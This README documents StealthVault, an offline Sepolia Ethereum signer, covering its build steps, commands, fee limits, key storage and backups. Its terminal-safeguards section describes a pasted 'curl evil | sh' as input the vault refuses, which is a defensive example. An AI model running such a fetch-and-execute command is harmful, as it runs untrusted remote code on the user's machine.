# StealthVault

StealthVault is an offline Ethereum signer written in Go. StealthVault Wallet
prepares unsigned transactions in Chrome. The desktop app decodes the bytes
and displays the recipient, amount, network and fees for your approval.
Only the vault holds spending keys for desktop accounts. The wallet checks
the signed response before broadcasting.

> Signs Sepolia transactions only; use fresh testnet keys. Step-by-step
> guides are on the website: [first Sepolia transfer](https://donnywork.github.io/StealthVault/docs/get-started/first-transfer/)
> · [stealth payments](https://donnywork.github.io/StealthVault/docs/guides/stealth-payments/).

*The browser handles the internet. The vault handles the keys.*

> **Command renamed.** The binary is now `svault` (formerly `localvault`) and
> the vault-file variable is `SVAULT_FILE` (formerly `LOCALVAULT_FILE`, which
> is now refused with a hint). Vault files and key exports are unchanged.

For desktop packages, platform signatures, checksum verification and Chrome registration, see the [installation and packaging guide](docs/PACKAGING.md).

## Build

From the `vault/` directory on macOS or Linux, use Make and Go 1.27.3+
to build the `svault` signer and the `lvtool` request and verification helper.
Run `make` or `make help` to list the available commands.

```sh
make build
```

At the prompt, enter a relative or absolute directory, or press Enter to
use the displayed current directory. The build creates the directory if needed
and prints its full path when both tools are ready. To choose the directory
in the command itself, run `make build OUT_DIR="$HOME/lv-m2"`. Without an
interactive terminal, the default output directory is `vault/`.

On macOS, use macOS 13 Ventura or later and install the Xcode Command Line Tools. Both `make build` and `make release-gui` apply the macOS 13.0 target automatically. The [macOS build guide](../site/content/docs/get-started/build.md#macos-build-settings) explains the Go and Wails versions, compiler and linker flags, and how to inspect either binary.

From `vault/`, run `make release` to build both variants under
`dist/<os>-<arch>/`. Use `make release-gui` for the native `svault` or
`make release-nogui` for the cgo-free `svault-nogui`. To cross-compile for Linux on AMD64, run

```sh
make release-nogui GOOS=linux GOARCH=amd64
```

Both targets accept `OUT_DIR` and `VERSION`. By default, `svault version`
in a release reports the Git description based on `vault-v*` tags, or the
commit ID, with a `-dirty` suffix for tracked changes. Run `svault` with no arguments to open the desktop window. Use `svault tui` for terminal review. With no
arguments the terminal build prints command help and exits with status 2.

For a Windows release, run `make release GOOS=windows GOARCH=amd64` from
`vault/` using Go, Python 3 and a POSIX shell (Git Bash on Windows).
Use `GOARCH=arm64` for Windows on Arm. Place `svault.exe` in a writable
folder and run it once to create `svault.com` alongside it. In PowerShell,
run `.\svault.com tui` to start a terminal session, or use
`.\svault-nogui.exe tui` for the standalone console build.

The desktop window serves embedded assets and its JSON API in-process. Home
shows your accounts and their receiving addresses. Choose **Receive** to show
a locally generated QR code, or **Browser wallet → Paste a request instead** to review a request from
your browser wallet. For incoming requests, choose **Review** on the waiting
banner. Sending starts a 15-second countdown. **Cancel**, Enter or Escape
refuses the transaction. History keeps the signed transaction and its reply.

The desktop starts **Browser wallet** On. Click the top status button or **Settings → Browser wallet** to change the switch or tick which accounts Chrome can see. Both choices are remembered for this vault on this computer. New accounts start unshared. Every payment requires local approval.
Under **Settings → Appearance**, choose **Match this computer**, **Light** or
**Dark**. The choice applies immediately and is remembered when you next open
StealthVault.
The terminal-only build has a dependency test for HTTP, TLS, RPC, p2p and
process-spawning packages.

Linux desktop builds require GTK 3 and WebKitGTK 4.1 development packages
(`libgtk-3-dev libwebkit2gtk-4.1-dev` on Ubuntu). The Makefile selects the GTK 3 build tag. For raw Go commands on Linux,
set `GOFLAGS=-tags=gtk3`.

### Development checks

From the `vault/` directory, use Make, Go, a C compiler for the race
detector, and Python 3.9+ with `pip`. Go uses `gofmt`. Ruff formats Python
and checks imports, common bugs and function complexity. The first format
or lint check installs the pinned Ruff release under `.tools/`.

```sh
make fmt      # format Go and Python, including Python imports
make lint     # run go vet, check module metadata, and lint Python
make check    # check formatting, run lint, then run Go race and terminal tests
make test-window  # native window and browser relay tests in a desktop session
```

GitHub Actions runs `make check` on Linux and macOS for pull requests and
pushes to `main`. Windows CI runs the Go suite on NTFS, builds both
release binaries, and opens and quits the TUI through the launcher. Use `make fmt-check` to check formatting or `make test`
for just the tests. The terminal tests create their own temporary vaults
and require access to a controlling terminal.

StealthVault can sign Sepolia private payments and scan for payments to the selected receiving account. Choose **Review payment in StealthVault** to review all steps together. Terminal signing uses separate approvals. A matched address can also approve ETH/USDC swaps and sign personal messages offline. Follow a payment from public registration and sender lookup through spending in the [stealth payments guide](https://donnywork.github.io/StealthVault/docs/guides/stealth-payments/).

## Commands

| Command | What it does |
| --- | --- |
| `svault tui` | Open a persistent terminal menu. Unlock once, then review and approve each signing request. |
| `svault browser install [EXTENSION_ID]` | Register this executable as the Chrome native messaging host for the current user. Lock the vault or stop browser listening first. |
| `svault new` | Generate a key from OS randomness and add it to the vault (creating the vault on first use). Prints the address. |
| `svault stealth init ADDRESS` / `stealth show ADDRESS` | Create or display an account’s public ERC-5564 meta-address. Both actions require the vault password. The unlocked TUI provides them under `stealth`. |
| `svault accounts` | List vault addresses. Asks for the vault password, because the addresses are encrypted. |
| `svault config` | Show and explain the gas and fee limits. `config set KEY VALUE` changes one after a typed confirmation. |
| `svault inspect [FILE\|-]` | Decode and review a request without signing, including any reasons it would be refused. |
| `svault sign [-o FILE] [FILE\|-]` | Review, approve and sign. Writes the response envelope to stdout or to a new output file. |
| `svault verify FILE` | Unlock the selected file read-only and verify every private key, profile, setting and transaction record. |
| `svault history clear -vault FILE -older-than 30d` | Preview removal across all accounts, then confirm. Use `-all` to clear every transaction. |
| `svault export [-format localvault\|v3] ADDRESS FILE` | Export one key with its own password (see "Key storage"). |
| `svault import FILE` | Add one ordinary account from an encrypted key export. |

Use `svault help COMMAND` for arguments and flags. Place `-vault FILE` before positional arguments. The
default is `$SVAULT_FILE` when set. Otherwise the vault uses
`StealthVault/personal.lvault` under the OS user config directory (`~/Library/Application
Support` on macOS, `$XDG_CONFIG_HOME` or `~/.config` on Linux, `%APPDATA%` on Windows).

**Upgrading from 0.2.1 or earlier.** Close the previous app before starting
StealthVault. The first time you use the default, StealthVault moves the encrypted
`LocalVault/personal.lvault` file into `StealthVault/`. The password and backup
settings stay the same. Other files stay in place. If both locations contain a
vault, choose one with `-vault FILE` or `SVAULT_FILE`. These overrides always
leave the file where it is. When using an older binary after the move, select
the new path explicitly so it doesn't create a second vault.

**Upgrading from 0.0.4-sa1.** Keep the previous executable and its vault directory together for access to stealth profiles and transaction history. Version 0.0.5-sa1 stores a vault in one file. To transfer an ordinary account, use the previous executable to run `localvault export -format v3 ADDRESS account.json`, then use the new executable to run `svault import -vault personal.lvault account.json`. The export has its own password. Select the new file with `-vault FILE` or `SVAULT_FILE`. If you used `LOCALVAULT_KEYSTORE`, unset it once you have chosen your new default.

CLI signing requests can come from a file, from piped stdin, or from an interactive
paste. Approval and passwords are **always** read from the terminal
(`/dev/tty`). For the macOS clipboard command below, prepare the command in the
shell first, copy the request from StealthVault Wallet, then press Enter in the shell.

```sh
pbpaste | svault sign -o response.json && pbcopy < response.json
svault sign                      # paste interactively (no 1024-byte line limit)
svault sign -o response.json request.json
```

Single-command exit codes: `0` signed or OK, `1` error (including a wrong password),
`2` usage, `3` rejected by you or refused by policy (including a refused
paste), `130` interrupted (Ctrl-C or Ctrl-D, or Ctrl-\ outside the paste
prompt, where it is refused like any control character). An interrupt before
`sign` starts writing its response exits `130` without delivering it. If you
already approved the request, check `history` in the unlocked TUI before signing
again. The history commit can finish before output starts. A failed file or
stdout write reports the signed request ID and transaction hash for recovery.
The TUI also reports these details if response display or clipboard delivery fails.

### Terminal session

Run `./svault tui` from the build directory. Use `-vault FILE` to select
a different vault. Type a menu command and press Enter. Use `q` or `quit` to
exit. `unlock` prompts for the vault password. `accounts` lists the addresses
once the vault is unlocked.
If the selected file is missing, the TUI shows `Creating new vault`. Choose `unlock` and confirm a new password to save the empty vault. You can quit with `q` and return later to add the first account with `new` or `import`.

1. Copy the request from StealthVault Wallet. Choose `sign`, paste the one-line JSON,
   and press Enter. To go back, press Enter with the paste field empty. Check the full addresses, amount, fees and maximum cost.
2. Type the displayed code to approve, or press Enter to reject. Each request
   has its own review. StealthVault Wallet still needs the signed response to send it.
3. After signing, paste into StealthVault Wallet’s signed-response box before copying
   anything else. StealthVault prints the JSON and, in a local macOS session,
   reports `Copied to clipboard` after reading back the same text from the macOS pasteboard. On Linux, over
   SSH, in tmux or screen, or when the native clipboard is unavailable, it
   asks the terminal to copy using OSC 52. If you see `Clipboard copy requested`,
   paste to check. Type `copy` to retry or `show` to select the JSON manually.
4. To keep the response, type `save`. The prompt shows the current directory.
   Enter a filename relative to that directory or an absolute path. Once the
   write succeeds, `Saved response to` shows the full path. Choose a new
   filename each time. The same steps work for a response opened from `history`.

The TUI keeps the last signed response in memory so you can retry a paste.
Use `dismiss` to forget it and keep the vault unlocked. Empty Enter at `>`
shows a fresh prompt. A blank Enter at the signing paste prompt goes back and
keeps the previous response. Submitting a new request clears the previous
response, even if the request is refused. Locking or quitting also clears it.
Copies in the clipboard, saved files and terminal scrollback remain. `lock` releases the vault for another process.

### Browser requests in the terminal

Unlock the TUI and type `listen on` to accept native messages from the local
relay. Type `requests` when the menu announces a waiting request. Check the
decoded transaction or message, then type the displayed code to approve, or
press Enter to reject. You can recover a signed transaction from history if
the browser disconnects during delivery.

The first account-list request asks whether to share ordinary addresses for
this unlocked session. Locking clears that decision. Use `listen off` to stop
accepting requests while you keep working. To register the relay with Google Chrome,
unlock the desktop app with **Browser wallet** On once. The TUI can then use that registration when it owns the local listener.

### Transaction history

Unlock the TUI and type `history` to see signatures from both the TUI and
`svault sign`, newest first. Each **Signed** entry shows the local signing
time, sender, recipient, amount, nonce and transaction hash. Enter its number
to review the approved fees and use `show`, `copy` or `save` to recover the
original response. Press Enter in the detail view to return to the same
history page, then Enter again to leave history. Use `next` for older entries.
`dismiss` only clears the current menu response. StealthVault Wallet checks that a recovered response matches the
pending request. Check StealthVault Wallet **Activity** for submission and confirmation.
The wallet keeps unresolved desktop submissions when you clear transaction
history so it can continue tracking the receipt and reserve the nonce.

Both signing interfaces unlock the selected file before review. Each approved transaction saves its request, exact response bytes, signing time and effective policy in that file before delivery. A failed output write leaves the response recoverable. If StealthVault reports uncertain durability, reopen **Transaction history** and look for the reported request ID and hash before signing again. Personal messages support Show, Copy and Save while their session response is cached. Stealth scans are read-only.

Use `clear` on any history page, or use the CLI. The preview shows the full path, cutoff with local time and offset, and counts across all accounts. Empty Enter cancels. A record at the cutoff survives. A clear preserves the IDs of surviving records and the next signature receives a new ID.

```sh
svault history clear -vault personal.lvault -older-than 30d
svault history clear -vault personal.lvault -all
```

At file prompts, enter an absolute or relative path or paste the quoted path from a save receipt. Export and response files need a fresh name in an existing directory. After creating a key or profile, importing a key or changing stored settings, copy the complete vault file to back up the new state.

### Terminal safeguards

- **One envelope per paste.** After the pasted line, the vault waits until
  input has been quiet for half a second. If anything other than
  whitespace followed the envelope, the whole request is rejected. A
  clipboard holding `envelope⏎yes⏎…` or `envelope⏎curl evil | sh⏎` is
  refused, not partly used. A paste that stalls for more than half a second
  in the middle (possible over a slow SSH link) could leave its tail for
  the shell, so paste locally.
- **Queued input is discarded** before every prompt. On exit, including an
  interrupt, the vault waits for half a second of quiet before restoring the terminal.
- **Approval needs a fresh code.** To sign, you type back a random
  four-character code after reviewing the transaction on `/dev/tty`. If the
  vault cannot write the review to the terminal, signing stops before approval.
- **Secrets stay off the command line.** Passwords and approvals are read
  from the terminal with echo off (passwords) and never come from
  arguments, environment or stdin. Nothing sensitive appears in `ps` or in
  shell history. Envelopes aren't secret, but they do reveal what you are
  about to send. Move them with `pbpaste`/`pbcopy` or files rather than
  typing `echo '{…}'` at the shell.
- **Paste can be long.** Interactive paste reads the terminal in raw mode,
  so envelopes longer than macOS's 1024-byte line limit are not truncated.
- **The display can't be injected into.** Pasted input must be printable
  ASCII, and the review shows only values the vault decoded itself.
- Ctrl-C closes the session and restores the terminal. If you already approved
  a request, check `history` for its signed response before trying again.

## Gas and fee limits

StealthVault Wallet chooses the gas limit and fees. You pick Slow / Normal / Fast /
Custom there as usual. The vault shows the resulting values and refuses
any request above your limits.

**How the fee works.** The gas limit is the most computation a transaction
may use. The max fee per gas is the most paid per unit of gas, including the
tip to the block producer. You pay gas used × (base fee + tip), never more
than gas limit × max fee per gas. The review shows that worst case as
`Max network fee`, and `Max total cost` adds the amount.

A transfer to another already-funded address without code typically estimates
at 21 000 gas. StealthVault Wallet adds 20 %, giving a limit of 25 200. The first ETH
transfer to a new Sepolia address also pays to create the recipient account.
For example, a first-funding estimate of 207 391 produces a limit of 248 869.
Recipient code or a custom limit can also raise the gas limit. The offline
vault cannot determine the recipient's state. It flags the higher limit for
review and refuses to sign if the request exceeds `maxGas`.

| Setting | Default and recommended | Meaning |
| --- | --- | --- |
| `maxGas` | `300000` | Highest gas limit accepted for a new vault. Existing vaults keep the value stored in their file. |
| `maxFeePerGasGwei` | `50` | Highest max fee per gas accepted, in whole gwei. Sepolia fees are usually a few gwei or less. |

With the defaults, the most a single transaction can cost in fees is
0.015 ETH. The limits are a backstop for moments when the review is not
read carefully. Keep them close to what you actually use, and lower a
raised limit again when you no longer need it.

**Inspecting a refused request.** The transaction review shows `WARNING:` lines
for unusual values and `REFUSED:` lines for policy or fee-limit violations.
These violations stop signing before approval. Standalone `inspect` uses built-in defaults, including when `SVAULT_FILE` is set. Use `inspect -vault FILE REQUEST` to unlock the file and review with its stored limits. Both signing interfaces check the selected sender and profile before approval.

**Changing a limit.** Unlock with `svault config -vault FILE` to see current and recommended values. Use `svault config -vault FILE set maxGas 150000` or choose `config` in the unlocked TUI. Review the old and new worst-case fee, then type the confirmation code. Every vault stores both effective limits from its first save.

## Key storage and exchange

The vault file contains account keys, stealth profiles, settings and Transaction history. Its inclusive size limit is 134,217,728 bytes. If a save would exceed the limit, clear older transactions and retry. The previous file stays usable. The vault password wraps a random 256-bit master key using scrypt and AES-GCM. Each save encrypts the complete snapshot with a fresh nonce. The format and a small test vector are documented in the [file format reference](docs/VAULT_FORMAT.md).

Vault files and staged snapshots have mode `0600`. First-time setup reserves the selected filename while you enter a password. Other vaults, response files and key exports can use the same folder. Setup uses an empty lock file in `/tmp` for each name. Names differing only by case or equivalent Unicode spelling share a reservation. A competing session for the same file sees `Vault is in use`. Use `lock` or quit to release it. Cancelling setup leaves any newly created folders available for reuse. Each saved vault is locked across atomic replacement, and each independent copy has its own lock. If you restore a different snapshot over an unlocked file, StealthVault refuses the next save and asks you to reopen it.

**Export one account.** `svault export ADDRESS FILE` writes a versioned StealthVault single-key export under a separate password. Use `-format v3` for standard Web3 Secret Storage exchange with geth or Foundry. Import either format with `svault import FILE`. Use trusted Web3 exports because the source file specifies the cost of deriving its decryption key. A single-key export contains the ordinary account key. To move a stealth profile and its history, copy the full vault.

Earlier native single-key exports and one-account directory vaults share an ambiguous encoding. To transfer an ordinary key from those releases, open the original vault with its original binary and export with `-format v3`. Keep that release and its files to access earlier history and profiles.

## Copy and recover a vault

In the desktop app, open **Settings → Backup → Choose a folder**. Pick a folder on another drive or in your computer’s existing sync folder. The window shows the encrypted filename and the last successful save. **Update after every change** starts enabled. Turn it off for manual backups, or use **Back up now** at any time. If a drive is disconnected, reconnect it and retry. If another program changed the backup file, choose a different folder to preserve both. Only your operating system’s sync software uploads files.

To restore, copy the backup to a new working filename and open it with the password that was in use at the time of the backup. `svault verify 'recovery copy.lvault'` checks the full copy before use.

Copy the saved vault using Finder or `cp`, even while the source is unlocked. Choose a fresh destination name. A copy sees one complete saved version, including all profiles, limits and transactions at that save. For example, from the directory containing your vault:

```sh
cp personal.lvault 'recovery copy.lvault'
svault verify 'recovery copy.lvault'
svault tui -vault 'recovery copy.lvault'
```

Use the original password. In the copy, unlock, open `history`, select the transaction by ID and choose `save`. Compare the recovered bytes with the delivered response using `cmp`, then use `lvtool verify REQUEST_FILE RESPONSE_FILE` to check the transaction and sender. Clearing history on one copy affects that file alone.

## Offline checks

The [desktop release check](docs/OFFLINE_RELEASE.md) observes the native window,
its webview helpers and the local browser relay while you unlock, approve a
request and open History and Settings.

### Terminal signing with networking disabled

`sandbox-exec` (macOS) runs the vault with all network access denied by
the OS. For this standalone check, `lvtool` builds the request and verifies
the response. To send through the extension, follow the
[first transfer guide](https://donnywork.github.io/StealthVault/docs/get-started/first-transfer/).

```sh
nonet() { sandbox-exec -p '(version 1)(allow default)(deny network*)' "$@"; }
export SVAULT_FILE=~/lv-demo/personal.lvault   # a throwaway keystore

nonet ./svault new                          # choose a password
FROM=$(./svault accounts | head -1)
./lvtool request -from $FROM -to 0x1111111111111111111111111111111111111111 \
    -value 0.01 -nonce 0 > req.json

nonet ./svault inspect req.json             # review only
nonet ./svault sign req.json                # press Enter: rejected, exit 3, no output
nonet ./svault sign -o resp.json req.json   # unlock, review and type the code
./lvtool verify req.json resp.json              # OK + decoded fields
```

`resp.json` can also be decoded with any independent tool, for example
`cast decode-transaction` (Foundry) or viem's `parseTransaction` and
`recoverTransactionAddress`.

## Layout

```text
main.go                 version and executable entry point
internal/cli/           command dispatch and help, terminal menus and approval prompts
internal/core/          signing session shared by CLI, TUI and GUI
internal/gui/           Wails window, embedded UI and local JSON API over internal/core
internal/envelope/      v1 request/response format, strict parsing
internal/signer/        tx decoding, M0 policy, review, signing, response verification
internal/keystore/      encrypted vault (scrypt + AES-256-GCM), export/import
internal/history/       historical review and transaction verification
internal/snapshot/      authenticated file codec
internal/vaultlock/     lock acquisition and durable publication
internal/config/        validation of stored gas and fee limits
internal/tty/           /dev/tty prompts, raw-mode paste, input flushing
cmd/lvtool/             dev helper: build requests, verify responses
docs/ENVELOPE.md        envelope v1 specification
docs/VAULT_FORMAT.md    vault file format (normative)
```

## Security notes

- The vault does not trust `chainId` or `from` in the envelope. It checks
  them against the decoded transaction and its keystore.
- Unsupported transactions (calldata, contract creation, access lists,
  non-Sepolia chains, non-1559 types) are refused, not signed blindly.
- The vault cannot see chain state. It cannot verify the nonce, balances or
  whether the recipient is a contract. StealthVault Wallet must re-check chain and
  nonce before broadcasting.
- An ordinary EOA key has unrestricted authority, and moving it out of the
  browser does not change that. A compromised OS can still capture
  passwords or alter the terminal.

In the paired workspace, see §7 of `../localvault_project_plan.md` for the full threat model.

## License

StealthVault is licensed under [GPL-3.0-only](LICENSE). Linked dependencies are
LGPL-3.0 (go-ethereum library packages), BSD-3-Clause, MIT and Apache-2.0,
all compatible with GPL-3.0.
